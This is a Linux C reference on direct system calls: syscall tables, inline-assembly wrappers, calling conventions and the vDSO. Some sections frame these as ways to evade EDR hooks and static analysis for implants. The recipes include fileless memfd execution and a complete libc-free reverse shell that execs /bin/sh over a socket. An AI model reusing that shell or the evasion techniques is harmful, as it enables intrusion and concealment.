# Direct Syscalls — Linux Systems C Reference

## syscall() Function

The libc `syscall()` wrapper lets you invoke any system call by number. It handles the arch-specific ABI, sets errno, and returns -1 on failure.

```c
#define _GNU_SOURCE
#include <unistd.h>
#include <sys/syscall.h>

// prototype: long syscall(long number, ...);

// examples
int fd = (int)syscall(SYS_openat, AT_FDCWD, "/tmp/test", O_RDONLY);
pid_t tid = (pid_t)syscall(SYS_gettid);
int mfd = (int)syscall(SYS_memfd_create, "payload", MFD_CLOEXEC);
```

`syscall()` is itself a libc function. It's hookable via `LD_PRELOAD` and shows up in libc's symbol table. For true libc-free operation, use inline assembly.

---

## x86_64 Syscall Numbers

Architecture-specific. These are for x86_64 (`__NR_*` or `SYS_*` from `<sys/syscall.h>`).

### File I/O

| Syscall | Number | Signature |
|---------|--------|-----------|
| `read` | 0 | `ssize_t read(int fd, void *buf, size_t count)` |
| `write` | 1 | `ssize_t write(int fd, const void *buf, size_t count)` |
| `open` | 2 | `int open(const char *path, int flags, mode_t mode)` |
| `close` | 3 | `int close(int fd)` |
| `stat` | 4 | `int stat(const char *path, struct stat *buf)` |
| `fstat` | 5 | `int fstat(int fd, struct stat *buf)` |
| `lstat` | 6 | `int lstat(const char *path, struct stat *buf)` |
| `lseek` | 8 | `off_t lseek(int fd, off_t offset, int whence)` |
| `pread64` | 17 | `ssize_t pread64(int fd, void *buf, size_t count, off_t offset)` |
| `pwrite64` | 18 | `ssize_t pwrite64(int fd, const void *buf, size_t count, off_t offset)` |
| `readv` | 19 | `ssize_t readv(int fd, const struct iovec *iov, int iovcnt)` |
| `writev` | 20 | `ssize_t writev(int fd, const struct iovec *iov, int iovcnt)` |
| `pipe` | 22 | `int pipe(int pipefd[2])` |
| `dup` | 32 | `int dup(int oldfd)` |
| `dup2` | 33 | `int dup2(int oldfd, int newfd)` |
| `dup3` | 292 | `int dup3(int oldfd, int newfd, int flags)` |
| `fcntl` | 72 | `int fcntl(int fd, int cmd, ...)` |
| `flock` | 73 | `int flock(int fd, int operation)` |
| `openat` | 257 | `int openat(int dirfd, const char *path, int flags, mode_t mode)` |
| `getdents64` | 217 | `int getdents64(int fd, struct linux_dirent64 *dirp, unsigned int count)` |
| `readlink` | 89 | `ssize_t readlink(const char *path, char *buf, size_t bufsiz)` |
| `readlinkat` | 267 | `ssize_t readlinkat(int dirfd, const char *path, char *buf, size_t bufsiz)` |

### Memory

| Syscall | Number | Signature |
|---------|--------|-----------|
| `mmap` | 9 | `void *mmap(void *addr, size_t len, int prot, int flags, int fd, off_t offset)` |
| `mprotect` | 10 | `int mprotect(void *addr, size_t len, int prot)` |
| `munmap` | 11 | `int munmap(void *addr, size_t len)` |
| `brk` | 12 | `int brk(void *addr)` |
| `mremap` | 25 | `void *mremap(void *old_addr, size_t old_size, size_t new_size, int flags, ...)` |
| `msync` | 26 | `int msync(void *addr, size_t len, int flags)` |
| `mincore` | 27 | `int mincore(void *addr, size_t len, unsigned char *vec)` |
| `madvise` | 28 | `int madvise(void *addr, size_t len, int advice)` |
| `mlock` | 149 | `int mlock(const void *addr, size_t len)` |
| `munlock` | 150 | `int munlock(const void *addr, size_t len)` |
| `mlockall` | 151 | `int mlockall(int flags)` |
| `memfd_create` | 319 | `int memfd_create(const char *name, unsigned int flags)` |

### Process

| Syscall | Number | Signature |
|---------|--------|-----------|
| `fork` | 57 | `pid_t fork(void)` |
| `vfork` | 58 | `pid_t vfork(void)` |
| `execve` | 59 | `int execve(const char *path, char *const argv[], char *const envp[])` |
| `exit` | 60 | `void exit(int status)` — **thread exit, not process** |
| `exit_group` | 231 | `void exit_group(int status)` — **process exit (what libc's _exit calls)** |
| `wait4` | 61 | `pid_t wait4(pid_t pid, int *status, int options, struct rusage *rusage)` |
| `kill` | 62 | `int kill(pid_t pid, int sig)` |
| `tkill` | 200 | `int tkill(pid_t tid, int sig)` |
| `tgkill` | 234 | `int tgkill(pid_t tgid, pid_t tid, int sig)` |
| `clone` | 56 | `long clone(unsigned long flags, void *stack, int *parent_tid, int *child_tid, unsigned long tls)` |
| `clone3` | 435 | `long clone3(struct clone_args *args, size_t size)` |
| `getpid` | 39 | `pid_t getpid(void)` — **cached by glibc, may not reflect namespace** |
| `gettid` | 186 | `pid_t gettid(void)` |
| `getppid` | 110 | `pid_t getppid(void)` |
| `getuid` | 102 | `uid_t getuid(void)` |
| `getgid` | 104 | `gid_t getgid(void)` |
| `geteuid` | 107 | `uid_t geteuid(void)` |
| `getegid` | 108 | `gid_t getegid(void)` |
| `setuid` | 105 | `int setuid(uid_t uid)` |
| `setgid` | 106 | `int setgid(gid_t gid)` |
| `setresuid` | 117 | `int setresuid(uid_t ruid, uid_t euid, uid_t suid)` |
| `setresgid` | 119 | `int setresgid(gid_t rgid, gid_t egid, gid_t sgid)` |
| `setsid` | 112 | `pid_t setsid(void)` |
| `prctl` | 157 | `int prctl(int option, unsigned long arg2, ..., unsigned long arg5)` |
| `ptrace` | 101 | `long ptrace(enum __ptrace_request request, pid_t pid, void *addr, void *data)` |

### Networking

| Syscall | Number | Signature |
|---------|--------|-----------|
| `socket` | 41 | `int socket(int domain, int type, int protocol)` |
| `connect` | 42 | `int connect(int sockfd, const struct sockaddr *addr, socklen_t addrlen)` |
| `accept` | 43 | `int accept(int sockfd, struct sockaddr *addr, socklen_t *addrlen)` |
| `accept4` | 288 | `int accept4(int sockfd, struct sockaddr *addr, socklen_t *addrlen, int flags)` |
| `sendto` | 44 | `ssize_t sendto(int sockfd, const void *buf, size_t len, int flags, const struct sockaddr *dest, socklen_t addrlen)` |
| `recvfrom` | 45 | `ssize_t recvfrom(int sockfd, void *buf, size_t len, int flags, struct sockaddr *src, socklen_t *addrlen)` |
| `sendmsg` | 46 | `ssize_t sendmsg(int sockfd, const struct msghdr *msg, int flags)` |
| `recvmsg` | 47 | `ssize_t recvmsg(int sockfd, struct msghdr *msg, int flags)` |
| `shutdown` | 48 | `int shutdown(int sockfd, int how)` |
| `bind` | 49 | `int bind(int sockfd, const struct sockaddr *addr, socklen_t addrlen)` |
| `listen` | 50 | `int listen(int sockfd, int backlog)` |
| `getsockname` | 51 | `int getsockname(int sockfd, struct sockaddr *addr, socklen_t *addrlen)` |
| `getpeername` | 52 | `int getpeername(int sockfd, struct sockaddr *addr, socklen_t *addrlen)` |
| `socketpair` | 53 | `int socketpair(int domain, int type, int protocol, int sv[2])` |
| `setsockopt` | 54 | `int setsockopt(int sockfd, int level, int optname, const void *optval, socklen_t optlen)` |
| `getsockopt` | 55 | `int getsockopt(int sockfd, int level, int optname, void *optval, socklen_t *optlen)` |

### Signals

| Syscall | Number | Signature |
|---------|--------|-----------|
| `rt_sigaction` | 13 | `int rt_sigaction(int signum, const struct sigaction *act, struct sigaction *oldact, size_t sigsetsize)` |
| `rt_sigprocmask` | 14 | `int rt_sigprocmask(int how, const sigset_t *set, sigset_t *oldset, size_t sigsetsize)` |
| `rt_sigreturn` | 15 | `int rt_sigreturn(void)` — used internally by signal trampoline |
| `signalfd4` | 289 | `int signalfd4(int fd, const sigset_t *mask, size_t sigsetlen, int flags)` |

### Misc / Security-Relevant

| Syscall | Number | Signature |
|---------|--------|-----------|
| `ioctl` | 16 | `int ioctl(int fd, unsigned long request, ...)` |
| `access` | 21 | `int access(const char *path, int mode)` |
| `pipe2` | 293 | `int pipe2(int pipefd[2], int flags)` |
| `alarm` | 37 | `unsigned int alarm(unsigned int seconds)` |
| `nanosleep` | 35 | `int nanosleep(const struct timespec *req, struct timespec *rem)` |
| `getcwd` | 79 | `char *getcwd(char *buf, size_t size)` |
| `chdir` | 80 | `int chdir(const char *path)` |
| `fchdir` | 81 | `int fchdir(int fd)` |
| `rename` | 82 | `int rename(const char *oldpath, const char *newpath)` |
| `mkdir` | 83 | `int mkdir(const char *path, mode_t mode)` |
| `rmdir` | 84 | `int rmdir(const char *path)` |
| `unlink` | 87 | `int unlink(const char *path)` |
| `chmod` | 90 | `int chmod(const char *path, mode_t mode)` |
| `chown` | 92 | `int chown(const char *path, uid_t owner, gid_t group)` |
| `chroot` | 161 | `int chroot(const char *path)` |
| `mount` | 165 | `int mount(const char *src, const char *target, const char *fstype, unsigned long flags, const void *data)` |
| `umount2` | 166 | `int umount2(const char *target, int flags)` |
| `pivot_root` | 155 | `int pivot_root(const char *new_root, const char *put_old)` |
| `unshare` | 272 | `int unshare(int flags)` — create new namespaces |
| `setns` | 308 | `int setns(int fd, int nstype)` — enter existing namespace |
| `seccomp` | 317 | `int seccomp(unsigned int operation, unsigned int flags, void *args)` |
| `getrandom` | 318 | `ssize_t getrandom(void *buf, size_t buflen, unsigned int flags)` |
| `memfd_create` | 319 | `int memfd_create(const char *name, unsigned int flags)` |
| `copy_file_range` | 326 | `ssize_t copy_file_range(int fd_in, off_t *off_in, int fd_out, off_t *off_out, size_t len, unsigned int flags)` |
| `statx` | 332 | `int statx(int dirfd, const char *path, int flags, unsigned int mask, struct statx *buf)` |
| `pidfd_open` | 434 | `int pidfd_open(pid_t pid, unsigned int flags)` |
| `process_vm_readv` | 310 | `ssize_t process_vm_readv(pid_t pid, const struct iovec *local_iov, ...)` |
| `process_vm_writev` | 311 | `ssize_t process_vm_writev(pid_t pid, const struct iovec *local_iov, ...)` |
| `fexecve` | 322 | Not a direct syscall — glibc implements via `execveat` |
| `execveat` | 322 | `int execveat(int dirfd, const char *path, char *const argv[], char *const envp[], int flags)` |

---

## Inline Assembly Syscalls

### x86_64

Calling convention: `syscall` instruction. Syscall number in `rax`, arguments in `rdi`, `rsi`, `rdx`, `r10`, `r8`, `r9`. Return value in `rax`. `rcx` and `r11` are clobbered by the kernel.

Note: **`r10` not `rcx`** for the 4th argument. The `syscall` instruction overwrites `rcx` with the return address.

```c
// 0-arg syscall
static inline long sys0(long nr) {
    long ret;
    __asm__ volatile (
        "syscall"
        : "=a"(ret)
        : "a"(nr)
        : "rcx", "r11", "memory"
    );
    return ret;
}

// 1-arg
static inline long sys1(long nr, long a1) {
    long ret;
    __asm__ volatile (
        "syscall"
        : "=a"(ret)
        : "a"(nr), "D"(a1)
        : "rcx", "r11", "memory"
    );
    return ret;
}

// 2-arg
static inline long sys2(long nr, long a1, long a2) {
    long ret;
    __asm__ volatile (
        "syscall"
        : "=a"(ret)
        : "a"(nr), "D"(a1), "S"(a2)
        : "rcx", "r11", "memory"
    );
    return ret;
}

// 3-arg
static inline long sys3(long nr, long a1, long a2, long a3) {
    long ret;
    __asm__ volatile (
        "syscall"
        : "=a"(ret)
        : "a"(nr), "D"(a1), "S"(a2), "d"(a3)
        : "rcx", "r11", "memory"
    );
    return ret;
}

// 4-arg — r10 for 4th arg (no GCC constraint letter, use register variable)
static inline long sys4(long nr, long a1, long a2, long a3, long a4) {
    long ret;
    register long r10 __asm__("r10") = a4;
    __asm__ volatile (
        "syscall"
        : "=a"(ret)
        : "a"(nr), "D"(a1), "S"(a2), "d"(a3), "r"(r10)
        : "rcx", "r11", "memory"
    );
    return ret;
}

// 5-arg
static inline long sys5(long nr, long a1, long a2, long a3, long a4, long a5) {
    long ret;
    register long r10 __asm__("r10") = a4;
    register long r8  __asm__("r8")  = a5;
    __asm__ volatile (
        "syscall"
        : "=a"(ret)
        : "a"(nr), "D"(a1), "S"(a2), "d"(a3), "r"(r10), "r"(r8)
        : "rcx", "r11", "memory"
    );
    return ret;
}

// 6-arg
static inline long sys6(long nr, long a1, long a2, long a3, long a4, long a5, long a6) {
    long ret;
    register long r10 __asm__("r10") = a4;
    register long r8  __asm__("r8")  = a5;
    register long r9  __asm__("r9")  = a6;
    __asm__ volatile (
        "syscall"
        : "=a"(ret)
        : "a"(nr), "D"(a1), "S"(a2), "d"(a3), "r"(r10), "r"(r8), "r"(r9)
        : "rcx", "r11", "memory"
    );
    return ret;
}
```

#### Usage examples

```c
// write(1, "hello\n", 6)
sys3(1, 1, (long)"hello\n", 6);

// socket(AF_INET, SOCK_STREAM, 0)
long fd = sys3(41, 2, 1, 0);

// memfd_create("", MFD_CLOEXEC)
long mfd = sys2(319, (long)"", 1);

// exit_group(0)
sys1(231, 0);

// mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0)
long addr = sys6(9, 0, 4096, 3, 0x22, -1, 0);
```

### x86 (32-bit, int 0x80)

Syscall number in `eax`, args in `ebx`, `ecx`, `edx`, `esi`, `edi`, `ebp`. Return in `eax`.

**Different syscall numbers than x86_64.** x86 uses the IA-32 syscall table (e.g., write=4, read=3, open=5, execve=11, fork=2, socket=359 or via socketcall=102).

```c
static inline long sys3_32(long nr, long a1, long a2, long a3) {
    long ret;
    __asm__ volatile (
        "int $0x80"
        : "=a"(ret)
        : "a"(nr), "b"(a1), "c"(a2), "d"(a3)
        : "memory"
    );
    return ret;
}

// write(1, msg, len) on x86 — note: SYS_write = 4 on i386
sys3_32(4, 1, (long)"hello\n", 6);
```

### ARM 32-bit (Thumb/ARM, svc #0)

Syscall number in `r7`, args in `r0`-`r5`. Return in `r0`.

ARM syscall numbers: base is 0 (unlike the old OABI base of 0x900000). `__NR_write=4`, `__NR_read=3`, `__NR_execve=11`, `__NR_socket=281`, `__NR_connect=283`, `__NR_bind=282`, `__NR_clone=120`, `__NR_exit=1`, `__NR_mmap2=192`.

```c
static inline long arm_sys3(long nr, long a1, long a2, long a3) {
    register long r7 __asm__("r7") = nr;
    register long r0 __asm__("r0") = a1;
    register long r1 __asm__("r1") = a2;
    register long r2 __asm__("r2") = a3;
    __asm__ volatile (
        "svc #0"
        : "=r"(r0)
        : "r"(r7), "r"(r0), "r"(r1), "r"(r2)
        : "memory"
    );
    return r0;
}

// ARM also supports svc #(nr) in old OABI, but EABI (modern) always uses svc #0 with r7
```

### AArch64 (ARM 64-bit, svc #0)

Syscall number in `x8`, args in `x0`-`x5`. Return in `x0`.

AArch64 syscall numbers are different from ARM32. They're closer to the "generic" table: `__NR_write=64`, `__NR_read=63`, `__NR_openat=56`, `__NR_close=57`, `__NR_execve=221`, `__NR_mmap=222`, `__NR_socket=198`, `__NR_connect=203`, `__NR_bind=200`, `__NR_clone=220`, `__NR_exit=93`, `__NR_exit_group=94`.

```c
static inline long aarch64_sys3(long nr, long a1, long a2, long a3) {
    register long x8 __asm__("x8") = nr;
    register long x0 __asm__("x0") = a1;
    register long x1 __asm__("x1") = a2;
    register long x2 __asm__("x2") = a3;
    __asm__ volatile (
        "svc #0"
        : "=r"(x0)
        : "r"(x8), "r"(x0), "r"(x1), "r"(x2)
        : "memory"
    );
    return x0;
}

// write(1, "hello\n", 6) on AArch64
aarch64_sys3(64, 1, (long)"hello\n", 6);
```

### MIPS (32-bit, syscall instruction)

Syscall number in `$v0`, args in `$a0`-`$a3` (4 register args max, rest on stack). Return in `$v0`, error flag in `$a3` (1 = error, `$v0` is positive errno).

MIPS syscall numbers: base offset of 4000 for o32 ABI. `__NR_write=4004`, `__NR_read=4003`, `__NR_open=4005`, `__NR_execve=4011`, `__NR_socket=4183`, `__NR_connect=4170`, `__NR_bind=4169`, `__NR_clone=4120`, `__NR_exit=4001`, `__NR_mmap2=4210`.

```c
static inline long mips_sys3(long nr, long a1, long a2, long a3) {
    register long v0 __asm__("$2") = nr;   // $v0
    register long a0 __asm__("$4") = a1;   // $a0
    register long a1r __asm__("$5") = a2;  // $a1
    register long a2r __asm__("$6") = a3;  // $a2
    register long a3r __asm__("$7");        // $a3 (error flag)
    __asm__ volatile (
        "syscall"
        : "=r"(v0), "=r"(a3r)
        : "r"(v0), "r"(a0), "r"(a1r), "r"(a2r)
        : "memory", "hi", "lo", "$8", "$9", "$10", "$11",
          "$12", "$13", "$14", "$15", "$24", "$25"
    );
    // MIPS returns positive errno in v0 with a3=1 on error
    if (a3r) return -v0;
    return v0;
}
```

**MIPS gotcha**: Unlike other architectures, MIPS doesn't return negative errno. It returns a positive error code in `$v0` and sets `$a3` to 1 to indicate an error. You must check the error flag.

---

## Syscall Calling Convention Summary

| Architecture | Instruction | Syscall # | Arg1 | Arg2 | Arg3 | Arg4 | Arg5 | Arg6 | Return | Error indication |
|-------------|-------------|-----------|------|------|------|------|------|------|--------|-----------------|
| x86_64 | `syscall` | rax | rdi | rsi | rdx | r10 | r8 | r9 | rax | rax = -errno |
| x86 (i386) | `int 0x80` | eax | ebx | ecx | edx | esi | edi | ebp | eax | eax = -errno |
| ARM (EABI) | `svc #0` | r7 | r0 | r1 | r2 | r3 | r4 | r5 | r0 | r0 = -errno |
| AArch64 | `svc #0` | x8 | x0 | x1 | x2 | x3 | x4 | x5 | x0 | x0 = -errno |
| MIPS o32 | `syscall` | $v0 | $a0 | $a1 | $a2 | $a3 | stack | stack | $v0 | $a3=1, $v0=+errno |
| MIPS n64 | `syscall` | $v0 | $a0 | $a1 | $a2 | $a3 | $a4 | $a5 | $v0 | $a3=1, $v0=+errno |

### Clobbered registers

- **x86_64**: `rcx` (saved RIP) and `r11` (saved RFLAGS) are destroyed by `syscall`.
- **x86**: No registers clobbered by `int 0x80` beyond the return value.
- **ARM/AArch64**: No registers clobbered beyond return.
- **MIPS**: `$at` ($1), `$t0`-`$t9`, `$hi`, `$lo` may be clobbered.

---

## Why Use Direct Syscalls

### Avoiding libc hooks

`LD_PRELOAD` and `PLT` hooking intercept libc wrappers (`open`, `read`, `connect`, etc.). Direct inline syscalls bypass:
- `LD_PRELOAD` hooks
- `PLT/GOT` overwrites
- Security monitoring that instruments libc (many EDR products)
- `seccomp` policies that only filter at the libc level (rare, but exists)

```c
// This goes through libc — hookable
int fd = open("/etc/shadow", O_RDONLY);

// This bypasses libc entirely
long fd = sys3(__NR_openat, AT_FDCWD, (long)"/etc/shadow", O_RDONLY);
```

### Static analysis evasion

Compiled binaries with direct syscalls don't import libc symbols. Import table analysis won't show `connect`, `send`, `recv`, `execve`, etc.

```c
// shows up in .dynsym / import table
connect(sockfd, addr, sizeof(addr));

// no symbol reference — just a syscall instruction
sys3(42, sockfd, (long)addr, sizeof(*addr));
```

### Reduced binary size

A fully static, libc-free binary with inline syscalls can be extremely small:

```c
// Minimal x86_64 program — no libc at all
// Compile: gcc -nostdlib -nostartfiles -static -o tiny tiny.c
void _start(void) {
    // write(1, "hello\n", 6)
    __asm__ volatile (
        "mov $1, %%rax\n"
        "mov $1, %%rdi\n"
        "lea msg(%%rip), %%rsi\n"
        "mov $6, %%rdx\n"
        "syscall\n"
        "mov $231, %%rax\n"  // exit_group
        "xor %%rdi, %%rdi\n"
        "syscall\n"
        "msg: .ascii \"hello\\n\"\n"
        ::: "rax", "rdi", "rsi", "rdx", "rcx", "r11", "memory"
    );
}
// Result after strip+sstrip: ~200 bytes
```

### Working without libc

For position-independent shellcode, in-memory loaders, or minimal implants that don't link libc at all:

```c
// no libc, no headers — define everything yourself
#define SYS_write       1
#define SYS_socket      41
#define SYS_connect     42
#define SYS_execve      59
#define SYS_exit_group  231
#define SYS_memfd_create 319

#define AF_INET    2
#define SOCK_STREAM 1

// then use inline syscalls for everything
```

---

## vDSO (Virtual Dynamic Shared Object)

The vDSO is a small shared library mapped by the kernel into every process's address space. It provides fast userspace implementations of certain syscalls that don't require a kernel context switch.

### What it accelerates

| Function | Without vDSO | With vDSO |
|----------|-------------|-----------|
| `clock_gettime` | Full syscall (~100ns) | Shared memory read (~20ns) |
| `gettimeofday` | Full syscall (~100ns) | Shared memory read (~20ns) |
| `time` | Full syscall | Shared memory read |
| `getcpu` | Full syscall | RDTSCP + shared memory |

The kernel maps a page of memory containing the current time and updates it on timer interrupts. The vDSO functions just read from this shared page — no privilege transition.

### How libc uses it

glibc/musl automatically detect and use the vDSO. When you call `clock_gettime()`, libc checks if a vDSO implementation exists and uses it. No action needed.

### Finding the vDSO

```c
#include <sys/auxv.h>

// the vDSO base address is in the auxiliary vector
void *vdso_base = (void *)getauxval(AT_SYSINFO_EHDR);
// this is the ELF header of the vDSO — you can parse it to find exported symbols
```

### Manually resolving vDSO symbols

For libc-free code that still wants vDSO speed:

```c
#include <elf.h>
#include <sys/auxv.h>

typedef int (*vdso_clock_gettime_t)(clockid_t, struct timespec *);

// parse the vDSO ELF to find __vdso_clock_gettime
static vdso_clock_gettime_t find_vdso_clock_gettime(void) {
    uintptr_t base = getauxval(AT_SYSINFO_EHDR);
    if (!base) return NULL;

    Elf64_Ehdr *ehdr = (Elf64_Ehdr *)base;
    Elf64_Shdr *shdr = (Elf64_Shdr *)(base + ehdr->e_shoff);

    // find .dynsym and .dynstr
    Elf64_Sym *symtab = NULL;
    const char *strtab = NULL;
    int sym_count = 0;

    for (int i = 0; i < ehdr->e_shnum; i++) {
        if (shdr[i].sh_type == SHT_DYNSYM) {
            symtab = (Elf64_Sym *)(base + shdr[i].sh_offset);
            sym_count = shdr[i].sh_size / shdr[i].sh_entsize;
        }
        if (shdr[i].sh_type == SHT_STRTAB && i != ehdr->e_shstrndx) {
            strtab = (const char *)(base + shdr[i].sh_offset);
        }
    }

    if (!symtab || !strtab) return NULL;

    for (int i = 0; i < sym_count; i++) {
        const char *name = strtab + symtab[i].st_name;
        // compare without strcmp (libc-free)
        if (name[0] == '_' && name[1] == '_' && name[2] == 'v' &&
            name[3] == 'd' && name[4] == 's' && name[5] == 'o' &&
            name[6] == '_' && name[7] == 'c' && name[8] == 'l') {
            // found __vdso_clock_gettime (simplified match)
            return (vdso_clock_gettime_t)(base + symtab[i].st_value);
        }
    }
    return NULL;
}

// usage
vdso_clock_gettime_t fast_clock = find_vdso_clock_gettime();
struct timespec ts;
if (fast_clock) {
    fast_clock(CLOCK_MONOTONIC, &ts);  // no syscall overhead
}
```

### vDSO in /proc

```bash
# see the vDSO mapping
cat /proc/self/maps | grep vdso
# 7fff12345000-7fff12346000 r-xp 00000000 00:00 0  [vdso]

# dump the vDSO ELF for analysis
dd if=/proc/self/mem bs=1 skip=$((0x7fff12345000)) count=4096 of=vdso.so 2>/dev/null
# or: cp /proc/self/auxv . && parse AT_SYSINFO_EHDR
```

### vDSO gotchas

- The vDSO address is randomized by ASLR on each exec.
- The vDSO is arch-specific. x86_64 vDSO exports different symbols than ARM64.
- `AT_SYSINFO_EHDR` is 33 on x86_64. Use `getauxval()` or parse `/proc/self/auxv`.
- On x86 32-bit, there's also `AT_SYSINFO` (32) which points to `__kernel_vsyscall` — the fast syscall entry point (uses `sysenter` instead of `int 0x80`).
- Some hardened kernels (grsecurity) disable or modify vDSO behavior.

---

## Practical Recipes

### memfd_create + fexecve: in-memory execution

```c
#define _GNU_SOURCE
#include <sys/syscall.h>
#include <unistd.h>
#include <string.h>

int memfd_exec(const void *elf_data, size_t elf_len, char *const argv[], char *const envp[]) {
    // create anonymous file in memory
    int mfd = (int)syscall(SYS_memfd_create, "", 1 /* MFD_CLOEXEC */);
    if (mfd == -1) return -1;

    // write ELF into memfd
    const uint8_t *p = elf_data;
    size_t remaining = elf_len;
    while (remaining > 0) {
        ssize_t n = write(mfd, p, remaining);
        if (n == -1) {
            if (errno == EINTR) continue;
            close(mfd);
            return -1;
        }
        p += n;
        remaining -= (size_t)n;
    }

    // execute from fd using execveat
    // AT_EMPTY_PATH means execute the fd itself, path=""
    syscall(SYS_execveat, mfd, "", argv, envp, 0x1000 /* AT_EMPTY_PATH */);

    // if we get here, execveat failed
    close(mfd);
    return -1;
}
```

### getdents64: raw directory listing (bypasses readdir libc)

```c
#include <sys/syscall.h>
#include <unistd.h>
#include <fcntl.h>

struct linux_dirent64 {
    uint64_t d_ino;
    int64_t  d_off;
    uint16_t d_reclen;
    uint8_t  d_type;
    char     d_name[];
};

void list_dir(const char *path) {
    int fd = open(path, O_RDONLY | O_DIRECTORY);
    if (fd == -1) return;

    char buf[4096];
    for (;;) {
        long nread = syscall(SYS_getdents64, fd, buf, sizeof(buf));
        if (nread <= 0) break;

        for (long pos = 0; pos < nread; ) {
            struct linux_dirent64 *d = (struct linux_dirent64 *)(buf + pos);
            // d->d_name, d->d_type (DT_REG=8, DT_DIR=4, DT_LNK=10)
            // process entry...
            pos += d->d_reclen;
        }
    }
    close(fd);
}
```

### process_vm_readv: read another process's memory

```c
#include <sys/uio.h>
#include <sys/syscall.h>

ssize_t read_remote_mem(pid_t pid, void *remote_addr, void *local_buf, size_t len) {
    struct iovec local  = { .iov_base = local_buf,   .iov_len = len };
    struct iovec remote = { .iov_base = remote_addr, .iov_len = len };

    // faster than ptrace PEEKDATA for bulk reads
    return syscall(SYS_process_vm_readv, pid, &local, 1, &remote, 1, 0);
    // requires CAP_SYS_PTRACE or same uid + YAMA ptrace_scope <= 1
}
```

### Raw socket without libc

```c
// fully libc-free TCP connect-back (x86_64)
static inline long sc3(long nr, long a1, long a2, long a3) {
    long ret;
    __asm__ volatile("syscall" : "=a"(ret) : "a"(nr), "D"(a1), "S"(a2), "d"(a3) : "rcx","r11","memory");
    return ret;
}
static inline long sc2(long nr, long a1, long a2) {
    long ret;
    __asm__ volatile("syscall" : "=a"(ret) : "a"(nr), "D"(a1), "S"(a2) : "rcx","r11","memory");
    return ret;
}
static inline long sc1(long nr, long a1) {
    long ret;
    __asm__ volatile("syscall" : "=a"(ret) : "a"(nr), "D"(a1) : "rcx","r11","memory");
    return ret;
}

struct sockaddr_in {
    uint16_t sin_family;
    uint16_t sin_port;    // network byte order
    uint32_t sin_addr;    // network byte order
    uint8_t  sin_zero[8];
};

void connect_back(uint32_t ip, uint16_t port) {
    // socket(AF_INET, SOCK_STREAM, 0)
    long fd = sc3(41, 2, 1, 0);
    if (fd < 0) sc1(231, 1);

    struct sockaddr_in sa = {
        .sin_family = 2,      // AF_INET
        .sin_port   = port,   // already in network byte order
        .sin_addr   = ip,     // already in network byte order
    };

    // connect
    sc3(42, fd, (long)&sa, 16);

    // dup2 stdin/stdout/stderr to socket
    sc2(33, fd, 0);  // dup2(fd, 0)
    sc2(33, fd, 1);  // dup2(fd, 1)
    sc2(33, fd, 2);  // dup2(fd, 2)

    // execve("/bin/sh", ["/bin/sh", NULL], NULL)
    char *sh = "/bin/sh";
    char *argv[] = { sh, 0 };
    sc3(59, (long)sh, (long)argv, 0);

    sc1(231, 0);  // exit_group
}
```

---

## Syscall Number Lookup

### At compile time

```c
#include <sys/syscall.h>

// SYS_* and __NR_* are equivalent
printf("memfd_create = %d\n", SYS_memfd_create);  // 319 on x86_64
printf("execveat = %d\n", __NR_execveat);          // 322 on x86_64
```

### At runtime / from shell

```bash
# find a syscall number
grep memfd_create /usr/include/asm/unistd_64.h
# or
ausyscall x86_64 memfd_create
# or
python3 -c "import ctypes; print(ctypes.CDLL(None).syscall.__doc__)"

# full table
cat /usr/include/asm/unistd_64.h
# or for cross-arch:
cat /usr/include/asm-generic/unistd.h
```

### Kernel source

The canonical tables are in the kernel source:
- x86_64: `arch/x86/entry/syscalls/syscall_64.tbl`
- x86 32: `arch/x86/entry/syscalls/syscall_32.tbl`
- ARM: `arch/arm/tools/syscall.tbl`
- AArch64: uses generic table `include/uapi/asm-generic/unistd.h`
- MIPS: `arch/mips/kernel/syscalls/syscall_o32.tbl`
